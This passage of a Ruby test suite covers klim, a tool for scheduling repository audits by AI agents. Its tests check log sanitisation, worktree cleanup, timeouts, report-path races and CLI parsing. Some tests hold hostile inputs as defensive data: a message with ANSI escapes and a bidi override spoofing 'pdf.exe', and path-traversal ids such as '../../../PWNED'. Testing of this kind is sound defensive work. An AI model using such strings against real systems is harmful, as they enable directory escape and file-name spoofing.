    assert_equal "error", rec["status"]
    report = File.read(rec["report_file"])
    assert_includes report, "agent_args"
    assert_includes report, "positional operands"
  end

  def test_runner_sanitizes_runner_error_message_in_report_and_err_log
    jobs = [{
      "id" => "unsafe-error-job", "name" => "Unsafe Error", "enabled" => true,
      "repo_dir" => @repo_dir, "source_type" => "prompt", "agent_type" => "agy",
      "audit_prompt" => "hi", "timeout_sec" => 30
    }]
    File.write(@config.jobs_file, JSON.pretty_generate(jobs))

    # CR, ANSI escapes and bidi controls in an exception message must not
    # reach the report body or the .err.log verbatim (the sibling rescues
    # already sanitize; this one did not).
    message = "attack\r\e[31mRED\e[0m\u202Epdf.exe\nsecond"
    boom = StandardError.new(message)
    rec = AuditManager::AgentRegistry.stub(:validate_agent_args!, ->(*) { raise boom }) do
      AuditManager::Runner.new(config: @config).run_job("unsafe-error-job")
    end

    assert_equal "error", rec["status"]
    report = File.read(rec["report_file"])
    err_log = File.read(rec["report_file"].sub(/\.md\z/, ".err.log"))
    sanitized = AuditManager::LogSanitizer.sanitize_message(message)
    expected_line = "Runner error: StandardError: #{sanitized}"

    [report, err_log].each do |text|
      assert_includes text, expected_line
      refute_includes text, "\e"
      refute_includes text, "\r"
      refute_includes text, "\u202E"
    end
  end

  def test_runner_resolves_script_interpreters_and_reports_missing_ones_explicitly
    runner = AuditManager::Runner.new(config: @config)

    # Success paths resolve to an absolute interpreter path instead of a bare
    # command name, on both the POSIX .ps1 and Windows non-.ps1 branches.
    AuditManager::AgentRegistry.stub(:resolve_binary, "/opt/pwsh") do
      assert_equal ["/opt/pwsh", "-NoProfile", "-NonInteractive", "-File", "/tmp/audit.ps1"],
                   runner.send(:resolve_script_command, "/tmp/audit.ps1", windows: false)
    end
    AuditManager::AgentRegistry.stub(:resolve_binary, "/opt/bash") do
      assert_equal ["/opt/bash", "/tmp/audit.sh"],
                   runner.send(:resolve_script_command, "/tmp/audit.sh", windows: true)
    end

    # Missing interpreters raise an explicit, actionable diagnostic instead of
    # letting Errno::ENOENT surface as an opaque "Runner error".
    AuditManager::AgentRegistry.stub(:resolve_binary, nil) do
      posix = assert_raises(AuditManager::MissingInterpreterError) do
        runner.send(:resolve_script_command, "/tmp/audit.ps1", windows: false)
      end
      assert_includes posix.message, "pwsh"
      assert_includes posix.message, "not found in PATH"
      assert_includes posix.message, "To fix"

      win = assert_raises(AuditManager::MissingInterpreterError) do
        runner.send(:resolve_script_command, "/tmp/audit.sh", windows: true)
      end
      assert_includes win.message, "bash"
      assert_includes win.message, "not found in PATH"
      assert_includes win.message, "To fix"
    end
  end

  def test_runner_reports_missing_posix_powershell_interpreter_in_job_report
    skip "POSIX-only missing pwsh behavior" if AuditManager::Platform.windows?
    script_path = File.join(@tmp_dir, "audit.ps1")
    File.write(script_path, "Write-Output 'never'\n")
    jobs = [{
      "id" => "missing-ps-job", "name" => "Missing PowerShell", "enabled" => true,
      "repo_dir" => @repo_dir, "source_type" => "file", "script_path" => script_path,
      "timeout_sec" => 30
    }]
    File.write(@config.jobs_file, JSON.pretty_generate(jobs))

    rec = AuditManager::AgentRegistry.stub(:resolve_binary, nil) do
      AuditManager::Runner.new(config: @config).run_job("missing-ps-job")
    end

    assert_equal "error", rec["status"]
    assert_equal 127, rec["exit_code"]
    report = File.read(rec["report_file"])
    assert_includes report, "interpreter 'pwsh' was not found in PATH"
    assert_includes report, "To fix"
    refute_includes report, "Runner error: Errno::ENOENT"
  end

  def test_runner_prompt_job_reports_missing_custom_agent_binary
    store = AuditManager::JobStore.new(@config)
    store.save({ "id" => "missing-agent-job", "name" => "Missing Agent", "enabled" => true,
                 "repo_dir" => @repo_dir, "agent_type" => "custom", "agent_bin" => "klim-nonexistent-agent",
                 "source_type" => "prompt", "audit_prompt" => "Inspect the repo", "timeout_sec" => 60 },
               creating: true)

    rec = AuditManager::AgentRegistry.stub(:resolve_binary, nil) do
      AuditManager::Runner.new(config: @config).run_job("missing-agent-job")
    end

    assert_equal "error", rec["status"], rec.inspect
    assert_equal 127, rec["exit_code"]
    assert_path_exists rec["report_file"]
    report = File.read(rec["report_file"])
    assert_includes report, "Cannot run job because agent binary 'klim-nonexistent-agent' (custom) was not found in PATH."
    assert(AuditManager::HistoryStore.new(@config).all.any? do |entry|
      entry["job_id"] == "missing-agent-job" && entry["status"] == "error" && entry["exit_code"] == 127
    end)
  end

  def test_worktree_manager_cleanup_surfaces_permission_and_out_of_path_failures
    wm = AuditManager::WorktreeManager.new(@config)
    @config.ensure_directories!

    outside = File.join(@tmp_dir, "outside-worktree")
    FileUtils.mkdir_p(outside)
    err = assert_raises(AuditManager::CleanupError) do
      wm.send(:cleanup_worktree!, @repo_dir, outside, "klim/any/branch", keep_branch: false)
    end
    assert_includes err.message, "outside"
    assert Dir.exist?(outside)

    inside = File.join(@config.worktrees_dir, "probe")
    FileUtils.mkdir_p(inside)
    boom = Errno::EACCES.new(inside)
    AuditManager::ProcessRunner.stub(:capture, ->(*_args, **_kwargs) { raise boom }) do
      err2 = assert_raises(AuditManager::CleanupError) do
        wm.send(:cleanup_worktree!, @repo_dir, inside, "klim/any/branch", keep_branch: false)
      end
      assert_includes err2.message, "EACCES"
    end

    failure = AuditManager::CleanupError.new("cleanup exploded")
    wm.stub(:cleanup_worktree!, ->(*) { raise failure }) do
      _out, err3_log = capture_io do
        err3 = assert_raises(AuditManager::CleanupError) do
          wm.with_isolated_worktree(repo_dir: @repo_dir, job_id: "cleanup-probe", timestamp_tag: "20261217-120000") { |_wt| nil }
        end
        assert_includes err3.message, "cleanup exploded"
      end
      assert_includes err3_log, "cleanup exploded"
    end
  end

  def test_worktree_cleanup_preserves_manifest_when_directory_removal_fails
    wm = AuditManager::WorktreeManager.new(@config)
    worktree_path = nil
    manifest_path = nil
    original_within_check = wm.method(:ensure_within_worktrees_dir!)
    # Fail only after the worktree directory exists, forcing cleanup down its
    # rm_rf fallback; stubbing rm_rf to a no-op leaves the directory in place.
    fail_when_present = lambda do |path|
      raise AuditManager::ValidationError, "simulated symlink mismatch" if File.exist?(path)

      original_within_check.call(path)
    end

    FileUtils.stub(:rm_rf, ->(*_args, **_kwargs) {}) do
      wm.stub(:ensure_within_worktrees_dir!, fail_when_present) do
        err = nil
        _out, err_log = capture_io do
          err = assert_raises(AuditManager::CleanupError) do
            wm.with_isolated_worktree(repo_dir: @repo_dir, job_id: "cleanup-manifest", timestamp_tag: "20261222-120000") do |wt|
              worktree_path = wt[:path]
              manifest_path = File.join(@config.worktree_meta_dir, "#{File.basename(worktree_path)}.json")
              File.write(File.join(worktree_path, "keep.txt"), "x\n")
            end
          end
        end
        assert_includes err.message, File.basename(worktree_path)
        assert_includes err.message, "still exists"
        assert_includes err_log, "still exists"
        assert Dir.exist?(worktree_path), "worktree directory must remain when removal fails"
        assert_path_exists manifest_path
        assert_equal 1, Dir.children(@config.worktree_meta_dir).size
      end
    end
  end

  def test_process_runner_timeout_kills_detached_descendants_and_reaps
    skip "setsid not available" unless system("command -v setsid >/dev/null 2>&1")

    marker = File.join(@tmp_dir, "detached-survivor.marker")
    FileUtils.rm_f(marker)
    script = "setsid sh -c 'sleep 2; touch #{Shellwords.escape(marker)}' >/dev/null 2>&1 & wait"
    started = Process.clock_gettime(Process::CLOCK_MONOTONIC)
    res = AuditManager::ProcessRunner.run(["bash", "-c", script], chdir: @repo_dir, timeout_sec: 0.5)
    elapsed = Process.clock_gettime(Process::CLOCK_MONOTONIC) - started
    assert_equal "timeout", res[:status]
    assert_operator elapsed, :<, 6, "timeout must not wait for detached descendants (took #{elapsed.round(1)}s)"

    sleep 2.5
    refute_path_exists marker, "detached descendant survived timeout"
  end

  def test_worktree_dry_run_skips_repo_inspection_and_real_identifiers
    commit = Open3.capture3("git", "rev-parse", "--short", "HEAD", chdir: @repo_dir).first.strip
    jobs = [{
      "id" => "wt-dry-job", "name" => "WT Dry", "enabled" => true,
      "repo_dir" => @repo_dir, "source_type" => "prompt",
      "workspace_mode" => "worktree_write", "agent_type" => "codex",
      "audit_prompt" => "hi", "timeout_sec" => 30
    }]
    File.write(@config.jobs_file, JSON.pretty_generate(jobs))

    ENV["AUDIT_DRY_RUN"] = "1"
    begin
      result = AuditManager::GitInspector.stub(:inspect_repo, ->(*) { raise "inspect_repo must be skipped in dry-run" }) do
        AuditManager::Runner.new(config: @config).run_job("wt-dry-job")
      end
    ensure
      ENV.delete("AUDIT_DRY_RUN")
    end
    assert_equal "ok", result["status"]
    report = File.read(result["report_file"])
    refute_includes report, @repo_dir
    refute_includes report, commit
    assert_includes report, "Dry-Run Report"
  end

  def test_config_agent_bin_override_rejects_path_that_escapes_trusted_root
    saved_bin = ENV["AUDIT_DEFAULT_AGENT_BIN"]
    saved_legacy = ENV["AUDIT_DEFAULT_AGY_BIN"]
    saved_path = ENV["PATH"]
    begin
      ENV.delete("AUDIT_DEFAULT_AGY_BIN")
      ENV["PATH"] = File.join(@data_dir, "bin") # single, controlled trusted root

      legit = File.join(@data_dir, "bin", "agent")
      ENV["AUDIT_DEFAULT_AGENT_BIN"] = legit
      capture_io { assert_equal legit, @config.default_agent_bin }

      # Textually under the trusted root, but resolves outside it via "..".
      escaping = File.join(@data_dir, "bin", "..", "..", "escape-agent")
      assert_equal File.join(@tmp_dir, "escape-agent"), File.expand_path(escaping)
      ENV["AUDIT_DEFAULT_AGENT_BIN"] = escaping
      assert_raises(AuditManager::ValidationError, "expected rejection of #{escaping.inspect}") do
        @config.default_agent_bin
      end
    ensure
      saved_bin.nil? ? ENV.delete("AUDIT_DEFAULT_AGENT_BIN") : ENV["AUDIT_DEFAULT_AGENT_BIN"] = saved_bin
      saved_legacy.nil? ? ENV.delete("AUDIT_DEFAULT_AGY_BIN") : ENV["AUDIT_DEFAULT_AGY_BIN"] = saved_legacy
      saved_path.nil? ? ENV.delete("PATH") : ENV["PATH"] = saved_path
    end
  end

  def test_runner_dry_run_lock_contention_does_not_inspect_repo
    store = AuditManager::JobStore.new(@config)
    store.save(
      {
        "id" => "dry-locked-job",
        "name" => "Dry Locked Job",
        "enabled" => true,
        "repo_dir" => @repo_dir,
        "source_type" => "inline",
        "timeout_sec" => "30"
      },
      inline_script: "#!/usr/bin/env bash\necho 'never runs'\n",
      creating: true
    )

    runner = AuditManager::Runner.new(config: @config)
    lock_path = File.join(@config.locks_dir, "dry-locked-job.lock")
    ENV["AUDIT_DRY_RUN"] = "1"
    begin
      File.open(lock_path, File::RDWR | File::CREAT, 0o644) do |f|
        assert f.flock(File::LOCK_EX | File::LOCK_NB)
        result = AuditManager::GitInspector.stub(:inspect_repo, ->(*) { raise "inspect_repo must be skipped in dry-run" }) do
          runner.run_job("dry-locked-job")
        end
        assert_equal "skipped_locked", result["status"]
        assert_nil result["report_file"]
      end
    ensure
      ENV.delete("AUDIT_DRY_RUN")
    end
  end

  def test_report_store_allocates_report_paths_atomically_under_concurrent_writes
    store = AuditManager::ReportStore.new(@config)
    job = { "id" => "race-job", "report_dir" => @config.reports_dir }
    tag = "20261215-120000"

    original_write_text = AuditManager::AtomicFile.method(:write_text)
    first_writer_at_write = Queue.new
    release_first_writer = Queue.new
    calls = 0
    calls_lock = Mutex.new

    # Pause the first content write until a second writer has also passed the
    # path-allocation step. Without an atomic reservation both writers pick
    # the same path and the second rename silently overwrites the first.
    blocking_write = lambda do |path, content, **kwargs|
      is_first = calls_lock.synchronize do
        calls += 1
        calls == 1
      end
      if is_first
        first_writer_at_write << true
        release_first_writer.pop
      end
      original_write_text.call(path, content, **kwargs)
    end

    results = [nil, nil]
    errors = [nil, nil]

    AuditManager::AtomicFile.stub(:write_text, blocking_write) do
      writer_one = Thread.new do
        results[0] = store.write_report(job: job, timestamp_tag: tag, report_body: "# Writer One\n")
      rescue StandardError => e
        errors[0] = e
      end

      Timeout.timeout(5) { first_writer_at_write.pop }

      writer_two = Thread.new do
        results[1] = store.write_report(job: job, timestamp_tag: tag, report_body: "# Writer Two\n")
      rescue StandardError => e
        errors[1] = e
      end

      release_first_writer << true
      [writer_one, writer_two].each(&:join)
    end

    assert_nil errors[0], errors[0]&.full_message.to_s
    assert_nil errors[1], errors[1]&.full_message.to_s
    refute_nil results[0]
    refute_nil results[1]
    refute_equal results[0][:report_path], results[1][:report_path],
                 "simultaneous writes must not receive the same report path"
    assert_includes File.read(results[0][:report_path]), "Writer One"
    assert_includes File.read(results[1][:report_path]), "Writer Two"
  end

  def test_report_store_rejects_traversal_in_job_id_and_timestamp_tag
    store = AuditManager::ReportStore.new(@config)
    job = { "id" => "traversal-job", "report_dir" => @config.reports_dir }

    escaped_tag = File.expand_path(File.join(@config.reports_dir, "audit-traversal-job-../../../PWNED.md"))
    bad_utf8 = "\xFFbad".dup.force_encoding("UTF-8")
    ["../../../PWNED", "../../PWNED", "/abs/PWNED", "sub/PWNED", "..", bad_utf8].each do |bad_tag|
      err = assert_raises(AuditManager::ValidationError, "expected rejection of tag #{bad_tag.inspect}") do
        store.write_report(job: job, timestamp_tag: bad_tag, report_body: "# Bad\n")
      end
      assert_includes err.message, "timestamp"
    end
    refute_path_exists escaped_tag, "traversal tag must not create files outside report_dir"

    escaped_id = File.expand_path(File.join(@config.reports_dir, "audit-../../../evil-20261215-120000.md"))
    ["../../../evil", "../../evil", "/abs/evil", "a/b", "..", bad_utf8].each do |bad_id|
      err = assert_raises(AuditManager::ValidationError, "expected rejection of id #{bad_id.inspect}") do
        store.write_report(job: job.merge("id" => bad_id), timestamp_tag: "20261215-120000", report_body: "# Bad\n")
      end
      assert_includes err.message, "job id"
    end
    refute_path_exists escaped_id, "traversal id must not create files outside report_dir"
    assert_empty Dir.glob(File.join(@config.reports_dir, "*")), "no reports should be written for rejected inputs"
  end

  def test_history_readers_hold_shared_lock_while_writer_rewrites
    [[:all, lambda(&:all)], [:tail, ->(h) { h.tail(5) }], [:count, lambda(&:count)]].each do |label, reader_fn|
      FileUtils.rm_f(@config.history_file)
      history = AuditManager::HistoryStore.new(@config)
      history.append({ "job_id" => "kept-#{label}", "status" => "ok", "timestamp" => "t1" })
      good_content = File.binread(@config.history_file)

      # Hold the exclusive lock on the stable lock file and leave a partial
      # JSON line on disk. A reader must wait on that same lock instead of
      # parsing (and silently dropping) the partial line.
      lock_file = File.join(@config.locks_dir, "_history_store.lock")
      File.open(@config.history_file, File::RDWR) do |writer|
        File.open(lock_file, File::RDWR | File::CREAT, 0o600) do |lock|
          lock.flock(File::LOCK_EX)
          writer.truncate(0)
          writer.write('{"job_id":"partial",')
          writer.flush

          reader_started = Queue.new
          result = Queue.new
          reader = Thread.new do
            reader_started << true
            result << reader_fn.call(history)
          end
          reader_started.pop

          completed_early = false
          begin
            Timeout.timeout(0.2) do
              sleep 0.01 while result.empty?
              completed_early = true
            end
          rescue Timeout::Error
            # Expected: a locked reader waits for the writer to release LOCK_EX.
          end
          refute completed_early, "#{label} must wait for the writer's LOCK_EX instead of reading a partial line"

          writer.truncate(0)
          writer.write(good_content)
          writer.flush
          lock.flock(File::LOCK_UN)

          records = result.pop
          if label == :count
            assert_equal 1, records, "#{label} must return the complete count"
          else
            assert_equal 1, records.size, "#{label} must return the complete record"
            assert_equal "kept-#{label}", records.first["job_id"]
          end
          reader.join
        end
      end
    end
  end

  def create_sample_job(id = "sample-local-audit", repo_dir: @repo_dir)
    AuditManager::JobStore.new(@config).save({
                                               "id" => id,
                                               "name" => "Sample Local Repo Audit",
                                               "enabled" => true,
                                               "repo_dir" => repo_dir,
                                               "source_type" => "prompt",
                                               "agent_type" => "agy",
                                               "audit_prompt" => "Perform a read-only audit on this repository.",
                                               "timeout_sec" => 300,
                                               "cron_expr" => "0 2 * * *"
                                             })
  end

  def test_update_checker_caches_and_compares_versions
    ENV.delete("KLIM_NO_UPDATE_CHECK")
    calls = 0
    checker = AuditManager::UpdateChecker.new(
      @config,
      current_version: "0.6.0",
      ttl_sec: 3600,
      fetcher: lambda {
        calls += 1
        "0.6.1"
      }
    )

    assert_equal "unchecked", checker.cached_status["status"]
    refute checker.cached_status["update_available"]

    t0 = Time.utc(2026, 12, 16, 12, 0, 0)
    res = checker.check!(now: t0)
    assert_equal 1, calls
    assert_equal "update_available", res["status"]
    assert_equal "0.6.1", res["latest_version"]
    assert res["update_available"]
    assert File.file?(@config.update_check_file)

    # Fresh cache hit skips fetcher completely
    cached = checker.check!(now: t0 + 60)
    assert_equal 1, calls
    assert_equal "update_available", cached["status"]

    # Stale cache re-fetches
    refreshed = checker.check!(now: t0 + 4000)
    assert_equal 2, calls
    assert_equal "0.6.1", refreshed["latest_version"]

    # Upgrading installed version past cached latest invalidates freshness immediately
    upgraded_calls = 0
    upgraded_checker = AuditManager::UpdateChecker.new(
      @config,
      current_version: "0.7.0",
      ttl_sec: 86_400,
      fetcher: lambda {
        upgraded_calls += 1
        "0.7.0"
      }
    )
    assert upgraded_checker.cached_status(now: t0 + 4010)["stale"]
    upgraded_res = upgraded_checker.check!(now: t0 + 4010)
    assert_equal 1, upgraded_calls
    assert_equal "up_to_date", upgraded_res["status"]
    assert_equal "0.7.0", upgraded_res["latest_version"]
    refute upgraded_res["stale"]

    # Up-to-date when current >= latest
    up_to_date_checker = AuditManager::UpdateChecker.new(
      @config,
      current_version: "0.6.1",
      fetcher: -> { "0.6.1" }
    )
    up_res = up_to_date_checker.check!(force: true, now: t0)
    assert_equal "up_to_date", up_res["status"]
    refute up_res["update_available"]

    # Graceful fallback on network failure
    failing_checker = AuditManager::UpdateChecker.new(
      @config,
      current_version: "0.6.0",
      fetcher: -> { raise SocketError, "offline" }
    )
    err_res = failing_checker.check!(force: true, now: t0)
    assert_equal "error", err_res["status"]
    assert_includes err_res["error"], "offline"

    # Async refresh respects cooldown after an offline failure
    FileUtils.rm_f(@config.update_check_file)
    AuditManager::UpdateChecker.reset_async_state!
    assert failing_checker.refresh_async_if_stale!(now: t0)
    refute failing_checker.refresh_async_if_stale!(now: t0)

    # Opt-out via KLIM_NO_UPDATE_CHECK=1
    ENV["KLIM_NO_UPDATE_CHECK"] = "1"
    disabled_res = checker.check!(force: true, now: t0)
    assert_equal "disabled", disabled_res["status"]
    refute disabled_res["update_available"]
  end

  def test_update_checker_treats_future_checked_at_as_stale
    ENV.delete("KLIM_NO_UPDATE_CHECK")
    calls = 0
    checker = AuditManager::UpdateChecker.new(
      @config,
      current_version: "0.7.2",
      ttl_sec: 86_400,
      fetcher: lambda {
        calls += 1
        "0.7.3"
      }
    )

    # A cached version newer than current avoids upgraded_past_cache (:61)
    # marking the entry stale, so only the future timestamp can do it.
    AuditManager::AtomicFile.write_json(
      @config.update_check_file,
      { "latest_version" => "99.0.0", "checked_at" => (Time.now.utc + 3600).iso8601 }
    )

    now = Time.now.utc
    status = checker.cached_status(now: now)
    assert_equal "update_available", status["status"]
    assert_equal "99.0.0", status["latest_version"]
    assert status["stale"], "a future checked_at must count as stale"

    refreshed = checker.check!(now: now)
    assert_equal 1, calls, "a stale cache must trigger a fresh fetch"
    assert_equal "0.7.3", refreshed["latest_version"]
    refute refreshed["stale"]
  end

  def test_cli_version_check_doctor_and_passive_tty_notice
    ENV.delete("KLIM_NO_UPDATE_CHECK")
    checker = AuditManager::UpdateChecker.new(
      @config,
      current_version: AuditManager::VERSION,
      fetcher: -> { "99.0.0" }
    )

    out = StringIO.new
    err = StringIO.new
    code = AuditManager::CLI.new(["version", "--check", "--json"], config: @config, stdout: out, stderr: err, update_checker: checker).run
    assert_equal 0, code
    parsed = JSON.parse(out.string)
    assert_equal "update_available", parsed["status"]
    assert_equal "99.0.0", parsed["latest_version"]

    # Passive notice appears on TTY stderr for interactive non-JSON commands
    tty_err = StringIO.new
    tty_err.define_singleton_method(:tty?) { true }
    out2 = StringIO.new
    code2 = AuditManager::CLI.new(["status"], config: @config, stdout: out2, stderr: tty_err, update_checker: checker).run
    assert_equal 0, code2
    assert_includes tty_err.string, "Update available:"
    assert_includes tty_err.string, "99.0.0"
    assert_includes tty_err.string, "gem update klim"

    # Never emits passive notice when --json is requested
    tty_err_json = StringIO.new
    tty_err_json.define_singleton_method(:tty?) { true }
    out_json = StringIO.new
    code_json = AuditManager::CLI.new(["status", "--json"], config: @config, stdout: out_json, stderr: tty_err_json, update_checker: checker).run
    assert_equal 0, code_json
    assert_empty tty_err_json.string

    # Doctor includes update status in JSON output
    out_doc = StringIO.new
    err_doc = StringIO.new
    code_doc = AuditManager::CLI.new(["doctor", "--json"], config: @config, stdout: out_doc, stderr: err_doc, update_checker: checker).run
    assert_equal 0, code_doc
    doc_json = JSON.parse(out_doc.string)
    assert_equal "update_available", doc_json.dig("update", "status")
  end

  def test_ui_displays_cached_update_badge_and_system_panel
    ENV.delete("KLIM_NO_UPDATE_CHECK")
    AuditManager::AtomicFile.write_json(
      @config.update_check_file,
      { "latest_version" => "99.0.0", "checked_at" => Time.now.utc.iso8601 }
    )

    get "/"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "nav-update-dot"
    assert_includes last_response.body, "99.0.0"

    get "/system"
    assert_equal 200, last_response.status
    assert_includes last_response.body, "v99.0.0 available"
    assert_includes last_response.body, "gem update klim"
    assert_includes last_response.body, "/system/check-updates"

    # Disabled state skips network and redirects cleanly on POST
    ENV["KLIM_NO_UPDATE_CHECK"] = "1"
    post "/system/check-updates"
    assert_equal 302, last_response.status
    assert_includes last_response.headers["Location"], "/system?notice="
  end

  # Long flags declared by cmd_<name> in the CLI implementation.
  def cli_command_flags(name)
    source = File.read(File.expand_path("../lib/audit_manager/cli_commands.rb", __dir__))
    body = source[/^    def cmd_#{name}\b.*?(?=^    def |\z)/m]
    raise "cmd_#{name} not found" unless body

    body.scan(/--[a-z][a-z-]*/).uniq
  end

  # OptionParser definition for jobs create --workspace, including wrapped lines.
  def cli_workspace_help_definition(source)
    lines = source.lines
    start = lines.index { |line| line.match?(/o\.on\(.*["']--workspace MODE["']/) }
    return nil unless start

    definition = +""
    depth = 0
    quote = nil
    escaped = false
    lines[start..].each do |line|
      definition << line
      line.each_char do |char|
        if quote
          if escaped
            escaped = false
          elsif char == "\\"
            escaped = true
          elsif char == quote
            quote = nil
          end
        elsif ['"', "'"].include?(char)
          quote = char
        elsif ["(", "{"].include?(char)
          depth += 1
        elsif [")", "}"].include?(char)
          depth -= 1
        end
      end
      break if depth <= 0
    end
    definition
  end

  def documented_command_row(doc, command)
    text = File.read(File.expand_path("../#{doc}", __dir__))
    row = text.lines.find { |line| line.start_with?("| `#{command}`") }
    raise "no table row for #{command} in #{doc}" unless row

    row
  end

  # Env-var names in the first cell of the first two tables (app env vars and
  # script env vars) of a config reference. Aliases in one cell are included;
  # column counts differ between EN and TR, so they are intentionally ignored.
  def documented_env_var_names(doc)
    text = File.read(File.expand_path("../#{doc}", __dir__))
    tables = []
    current = []
    text.each_line do |line|
      if line.start_with?("|")
        current << line
      elsif !current.empty?
        tables << current
        current = []
      end
    end
    tables << current unless current.empty?

    tables.first(2).flat_map do |rows|
      rows.flat_map { |row| row.split("|")[1].to_s.scan(/`((?:AUDIT|KLIM)_[A-Z0-9_]+)`/).flatten }
    end.uniq.sort
  end

  def test_update_check_error_emits_boolean_update_available
    ENV.delete("KLIM_NO_UPDATE_CHECK")
    failing = AuditManager::UpdateChecker.new(
      @config,
      current_version: "0.6.0",
      fetcher: -> { raise SocketError, "offline" }
    )
    res = failing.check!(force: true)
    assert_equal "error", res["status"]
    assert_equal false, res["update_available"], "error result must not emit null"

    out = StringIO.new
    err = StringIO.new
    code = AuditManager::CLI.new(["version", "--check", "--json"], config: @config, stdout: out, stderr: err, update_checker: failing).run
    assert_equal 0, code, err
    parsed = JSON.parse(out.string)
    assert_equal "error", parsed["status"]
    assert_includes [true, false], parsed["update_available"]
    refute_nil parsed["update_available"]
  end

  def test_cli_rejects_extra_positional_arguments
    create_sample_job("extra-args-job-a")
    create_sample_job("extra-args-job-b")

    [
      [["run", "extra-args-job-a", "extra-args-job-b", "--dry-run"], "extra-args-job-b"],
      [["run", "--all", "extra-args-job-a", "--dry-run"], "extra-args-job-a"],
      [["chains", "run", "chain-a", "chain-b"], "chain-b"],
      [["chains", "runs", "chain-a", "chain-b"], "chain-b"],
      [["reports", "extra-args-job-a", "extra-args-job-b"], "extra-args-job-b"]
    ].each do |argv, unexpected|
      code, _out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_includes err, "Unexpected arguments"
      assert_includes err, unexpected
    end
  end

  def test_cli_enabled_coercion_is_strict_across_status_jobs_and_run_all
    create_sample_job("string-false-job")
    jobs = AuditManager::AtomicFile.load_records(@config.jobs_file, "jobs.json")
    jobs.find { |j| j["id"] == "string-false-job" }["enabled"] = "false"
    AuditManager::AtomicFile.write_json(@config.jobs_file, jobs)

    code, out, err = run_cli(["status", "--json"])
    assert_equal 0, code, err
    assert_equal 0, JSON.parse(out)["jobs_enabled"]

    code, out, err = run_cli(["jobs", "list"])
    assert_equal 0, code, err
    line = out.lines.find { |l| l.include?("string-false-job") }
    refute_nil line
    assert_includes line, "paused"

    code, out, err = run_cli(["run", "--all", "--dry-run"])
    assert_equal 0, code, err
    assert_includes out, "No enabled jobs to run."
  end

  def test_cli_eacces_is_one_line_without_backtrace
    bad_store = Object.new
    def bad_store.all
      raise Errno::EACCES, "Permission denied - jobs.json"
    end

    code = nil
    err = nil
    AuditManager::JobStore.stub(:new, bad_store) do
      code, _out, err = run_cli(["status"])
    rescue StandardError => e
      flunk "CLI leaked #{e.class}: #{e.message}"
    end
    assert_equal 2, code
    assert_equal 1, err.lines.count
    assert_includes err, "Permission denied"
    refute_match(/:\d+:in /, err)
  end

  def test_cli_lang_flag_is_parsed_anywhere_before_command
    code, _out, err = run_cli(["status", "--lang", "tr", "--json"])
    assert_equal 0, code, err
    assert_equal "tr", AuditManager::I18n.locale

    code, _out, err = run_cli(["--lang=en", "status", "--json"])
    assert_equal 0, code, err
    assert_equal "en", AuditManager::I18n.locale

    [[["--lang"], "requires a value"], [["--lang="], "requires a value"]].each do |argv, fragment|
      code, _out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_includes err, "--lang"
      assert_includes err, fragment
    end

    code, _out, err = run_cli(["status", "--lang", "bogus"])
    assert_equal 2, code
    assert_equal 1, err.lines.count, err
    assert_includes err, "Unknown locale"
    assert_includes err, "bogus"
  end

  def test_cli_lang_flag_stops_at_marker_and_skips_option_values
    AuditManager::I18n.locale = "tr"

    # `--` ends global option scanning; the token stays with the handler.
    code, _out, err = run_cli(["run", "--", "--lang=en"])
    assert_equal 2, code, err
    assert_equal "tr", AuditManager::I18n.locale
    assert_includes err, "--lang=en"
    refute_includes err, "Unknown locale"

    # A value-taking option keeps a `--lang=...` token meant for it.
    code, out, err = run_cli([
                               "jobs", "create",
                               "--id", "lang-value-job",
                               "--name", "Lang Value Job",
                               "--repo", @repo_dir,
                               "--prompt", "--lang=tr",
                               "--json"
                             ])
    assert_equal 0, code, err
    assert_equal "--lang=tr", JSON.parse(out)["audit_prompt"]
    assert_equal "tr", AuditManager::I18n.locale
  end

  def test_cli_abbreviated_value_taking_option_keeps_lang_value_token
    AuditManager::I18n.locale = "en"

    # `--na` is OptionParser's unique abbreviation for `--name`, which takes a
    # value; the following `--lang=tr` must stay with it, not switch locale.
    code, out, err = run_cli([
                               "jobs", "create",
                               "--na", "--lang=tr",
                               "--id", "abbrev-lang-job",
                               "--repo", @repo_dir,
                               "--prompt", "Test prompt",
                               "--json"
                             ])
    assert_equal 0, code, err
    assert_equal "--lang=tr", JSON.parse(out)["name"]
    assert_equal "en", AuditManager::I18n.locale
  end

  def test_cli_bootstrap_error_is_one_sanitized_line_with_exit_two
    blocker = File.join(@tmp_dir, "not-a-directory")
    File.write(blocker, "data")
    bad_data_dir = File.join(blocker, "data")

    env = ISOLATED_ENV_KEYS.to_h { |key| [key, nil] }
    env["KLIM_DATA_DIR"] = bad_data_dir
    env["AUDIT_DATA_DIR"] = bad_data_dir
    env["KLIM_NO_UPDATE_CHECK"] = "1"

    exe = File.expand_path("../exe/klim", __dir__)
    _out, err, status = Open3.capture3(env, RbConfig.ruby, exe, "status", chdir: @tmp_dir)

    assert_equal 2, status.exitstatus, err
    assert_equal 1, err.lines.count, err
    assert_includes err, "Error:"
    refute_includes err, "from exe/klim"
    refute_match(/:\d+:in /, err)
  end

  def test_cli_chain_subcommands_reject_extra_args_and_honor_json
    create_sample_job("chain-json-step")
    code, out, err = run_cli(["chains", "create", "--id", "json-chain", "--name", "JSON Chain",
                              "--steps", "chain-json-step", "--json"])
    assert_equal 0, code, err
    assert_equal "json-chain", JSON.parse(out)["id"]

    {
      ["chains", "show", "json-chain", "extra"] => "extra",
      ["chains", "create", "--id", "x", "--name", "X", "--steps", "chain-json-step", "extra"] => "extra",
      ["chains", "delete", "json-chain", "extra"] => "extra",
      ["chains", "enable", "json-chain", "extra"] => "extra",
      ["chains", "disable", "json-chain", "extra"] => "extra"
    }.each do |argv, fragment|
      code, _out, err = run_cli(argv)
      assert_equal 2, code, "#{argv.inspect}: #{err}"
      assert_equal 1, err.lines.count, err
      assert_includes err, "Unexpected arguments"
      assert_includes err, fragment
    end

    code, out, err = run_cli(["chains", "show", "--json", "json-chain"])
    assert_equal 0, code, err
    assert_equal "json-chain", JSON.parse(out)["id"]

    %w[delete enable disable].each do |action|
      id = "json-chain-#{action}"
      code, _out, err = run_cli(["chains", "create", "--id", id, "--name", "JSON Chain",
                                 "--steps", "chain-json-step", "--json"])
      assert_equal 0, code, err

      code, out, err = run_cli(["chains", action, id, "--json"])
      assert_equal 0, code, "#{action}: #{err}"
      assert_kind_of Hash, JSON.parse(out)
      refute_match(/Chain '/, out)
    end
  end

  def test_cli_cron_status_sanitizes_control_characters
    fake_scheduler = Object.new
